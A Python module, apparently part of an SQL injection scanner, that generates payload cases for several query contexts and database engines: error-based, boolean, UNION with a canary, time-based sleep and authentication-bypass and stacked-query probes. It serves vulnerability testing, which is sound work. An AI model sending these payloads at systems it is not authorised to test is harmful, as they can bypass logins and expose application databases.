"""Kho test case theo DBMS/ngữ cảnh — chỉ dữ liệu, không thực thi."""

from __future__ import annotations

from dataclasses import dataclass

import config


@dataclass(frozen=True)
class ErrorCase:
    test_id: str
    name: str
    technique: str
    input_value: str
    context: str = "auto"


@dataclass(frozen=True)
class BooleanCase:
    test_id: str
    name: str
    technique: str
    true_value: str
    false_value: str
    context: str = "auto"


@dataclass(frozen=True)
class UnionCase:
    test_id: str
    name: str
    technique: str
    payload_template: str
    canary: str
    context: str = "single_quote"


@dataclass(frozen=True)
class TimingCase:
    test_id: str
    name: str
    technique: str
    input_value: str
    sleep_seconds: int = 0
    engine: str = "mysql"


@dataclass(frozen=True)
class ProbeCase:
    """Probe vượt xác thực / nhiều câu lệnh; chỉ quan sát phản hồi, không đọc dữ liệu."""

    test_id: str
    name: str
    technique: str
    input_value: str
    probe: str = "auth_bypass"
    context: str = "auto"


CANARY = "ztrongz_canary_9f2a"

# Ngữ cảnh chèn: payload lỗi, cặp Boolean, tiền tố UNION và tiền tố Timing.
# Mỗi ngữ cảnh mô phỏng một dạng biểu thức SQL trong ứng dụng đích.
_CONTEXT_SPEC: dict[str, dict] = {
    "single_quote": {
        "errors": [
            ("err_quote_single", "single quote", "1'"),
            ("err_backslash", "trailing backslash", "1\\"),
        ],
        "bool": [
            ("bool_quoted", "quoted AND 1=1 / 1=2", "1' AND '1'='1", "1' AND '1'='2"),
        ],
        "union_prefix": "1'",
        "timing_prefix": "1' AND ",
    },
    "double_quote": {
        "errors": [
            ("err_quote_double", "double quote", '1"'),
            ("err_double_paren", "double quote + paren", '1")'),
        ],
        "bool": [
            (
                "bool_double",
                "double quote AND true / false",
                '1" AND "1"="1',
                '1" AND "1"="2',
            ),
        ],
        "union_prefix": '1"',
        "timing_prefix": '1" AND ',
    },
    "numeric": {
        "errors": [
            ("err_numeric_paren", "numeric unbalanced paren", "1)"),
            ("err_numeric_comma", "numeric stray comma", "1,"),
        ],
        "bool": [
            ("bool_numeric", "numeric AND 1=1 / 1=2", "1 AND 1=1", "1 AND 1=2"),
        ],
        "union_prefix": "1",
        "timing_prefix": "1 AND ",
    },
    "paren": {
        "errors": [
            ("err_paren", "unbalanced paren", "1')"),
        ],
        "bool": [
            (
                "bool_paren",
                "paren AND true / false",
                "1') AND ('1'='1",
                "1') AND ('1'='2",
            ),
        ],
        "union_prefix": "1')",
        "timing_prefix": "1') AND ",
    },
    "paren2": {
        "errors": [
            ("err_paren2", "nested paren", "1'))"),
        ],
        "bool": [
            (
                "bool_paren2",
                "nested paren OR true / false",
                "zz')) OR 1=1-- -",
                "zz')) OR 1=2-- -",
            ),
        ],
        "union_prefix": "1'))",
        "timing_prefix": "1')) AND ",
    },
    "like": {
        "errors": [
            ("err_like", "LIKE wildcard break", "1%'"),
        ],
        "bool": [
            (
                "bool_like",
                "LIKE AND true / false",
                "1%' AND '1'='1",
                "1%' AND '1'='2",
            ),
        ],
        "union_prefix": "1%'",
        "timing_prefix": "1%' AND ",
    },
    "order_by": {
        "errors": [
            ("err_order_by_comma", "ORDER BY stray comma", "1,"),
            ("err_order_by_paren", "ORDER BY unbalanced paren", "1)"),
        ],
        "bool": [
            (
                "bool_order_by",
                "ORDER BY AND true / false",
                "1 AND 1=1",
                "1 AND 1=2",
            ),
        ],
        "union_prefix": "1",
        "timing_prefix": "1 AND ",
    },
    "in_clause": {
        "errors": [
            ("err_in_clause", "IN clause break", "1)"),
        ],
        "bool": [
            (
                "bool_in_clause",
                "IN clause AND true / false",
                "1) AND 1=1-- -",
                "1) AND 1=2-- -",
            ),
        ],
        "union_prefix": "1)",
        "timing_prefix": "1) AND ",
    },
}


def _selected_contexts(context: str) -> list[str]:
    if context in _CONTEXT_SPEC:
        return [context]
    return list(_CONTEXT_SPEC)


def error_cases(profile: str = "auto", context: str = "auto") -> list[ErrorCase]:
    out: list[ErrorCase] = []
    for ctx in _selected_contexts(context):
        for test_id, name, payload in _CONTEXT_SPEC[ctx]["errors"]:
            out.append(ErrorCase(test_id, name, "error", payload, ctx))
    return out


def boolean_cases(profile: str = "auto", context: str = "auto") -> list[BooleanCase]:
    out: list[BooleanCase] = []
    for ctx in _selected_contexts(context):
        for test_id, name, true_value, false_value in _CONTEXT_SPEC[ctx]["bool"]:
            out.append(
                BooleanCase(test_id, name, "boolean", true_value, false_value, ctx)
            )
    return out


def probe_cases(profile: str = "auto", context: str = "auto") -> list[ProbeCase]:
    cases = [
        ProbeCase(
            "auth_or_true",
            "auth bypass OR true",
            "error",
            "' OR 1=1-- -",
            "auth_bypass",
            "single_quote",
        ),
        ProbeCase(
            "auth_admin_comment",
            "auth bypass admin comment",
            "error",
            "admin'-- -",
            "auth_bypass",
            "single_quote",
        ),
        ProbeCase(
            "auth_numeric_or",
            "auth bypass numeric OR true",
            "error",
            "1 OR 1=1-- -",
            "auth_bypass",
            "numeric",
        ),
        ProbeCase(
            "stacked_select",
            "stacked SELECT probe",
            "error",
            "1'; SELECT 1-- -",
            "stacked",
            "single_quote",
        ),
    ]
    if context in _CONTEXT_SPEC:
        cases = [c for c in cases if c.context == context]
    return cases


def _resolved_union_contexts(context: str) -> list[str]:
    if context in _CONTEXT_SPEC:
        return [context]
    # Mặc định chỉ dò 3 ngữ cảnh phổ biến để giữ ngân sách request.
    return [c for c in ("single_quote", "numeric", "paren2") if c in _CONTEXT_SPEC]


def _union_payload(context: str, columns: int, profile: str) -> str:
    items = [f"'{CANARY}'"] + ["NULL"] * (columns - 1)
    select_list = ",".join(items)
    prefix = _CONTEXT_SPEC.get(context, {}).get("union_prefix", "1'")
    from_dual = " FROM dual" if profile == "oracle" else ""
    return f"{prefix} UNION SELECT {select_list}{from_dual}-- -"


def union_cases(
    max_columns: int, profile: str = "auto", context: str = "auto"
) -> list[UnionCase]:
    out: list[UnionCase] = []
    for ctx in _resolved_union_contexts(context):
        for n in range(1, max_columns + 1):
            test_id = f"union_{n}" if ctx == "single_quote" else f"union_{ctx}_{n}"
            name = f"union {n} column(s) [{ctx}]"
            out.append(
                UnionCase(
                    test_id=test_id,
                    name=name,
                    technique="union",
                    payload_template=_union_payload(ctx, n, profile),
                    canary=CANARY,
                    context=ctx,
                )
            )
    return out


def _prefix(context: str) -> str:
    spec = _CONTEXT_SPEC.get(context)
    if spec:
        return spec["timing_prefix"]
    return "1' AND "


def _base(context: str) -> str:
    prefix = _prefix(context)
    return prefix[: -len(" AND ")] if prefix.endswith(" AND ") else "1'"


def timing_cases(profile: str = "auto", context: str = "auto") -> list[TimingCase]:
    engine = profile if profile != "auto" else "mysql"
    if engine not in ("mysql", "postgresql", "mssql", "sqlite", "oracle"):
        engine = "mysql"
    prefix = _prefix(context)
    base = _base(context)
    out: list[TimingCase] = []
    for sec in (1, 3):
        if engine == "postgresql":
            expr = f"(SELECT 1 FROM pg_sleep({sec}))=1"
            payload = f"{prefix}{expr}-- -"
        elif engine == "mssql":
            payload = f"{base}; WAITFOR DELAY '0:0:{sec}'-- -"
        elif engine == "oracle":
            payload = f"{prefix}DBMS_PIPE.RECEIVE_MESSAGE('sqli',{sec})=0-- -"
        else:
            # MySQL/MariaDB và mặc định lab (SQLite có thể có SLEEP do app/hook).
            payload = f"{prefix}SLEEP({sec})-- -"
        suffix = "" if profile == "auto" else f"_{engine}"
        out.append(
            TimingCase(
                test_id=f"timing_sleep_{sec}{suffix}",
                name=f"{engine} sleep {sec}s probe",
                technique="timing",
                input_value=payload,
                sleep_seconds=sec,
                engine=engine,
            )
        )
    return out
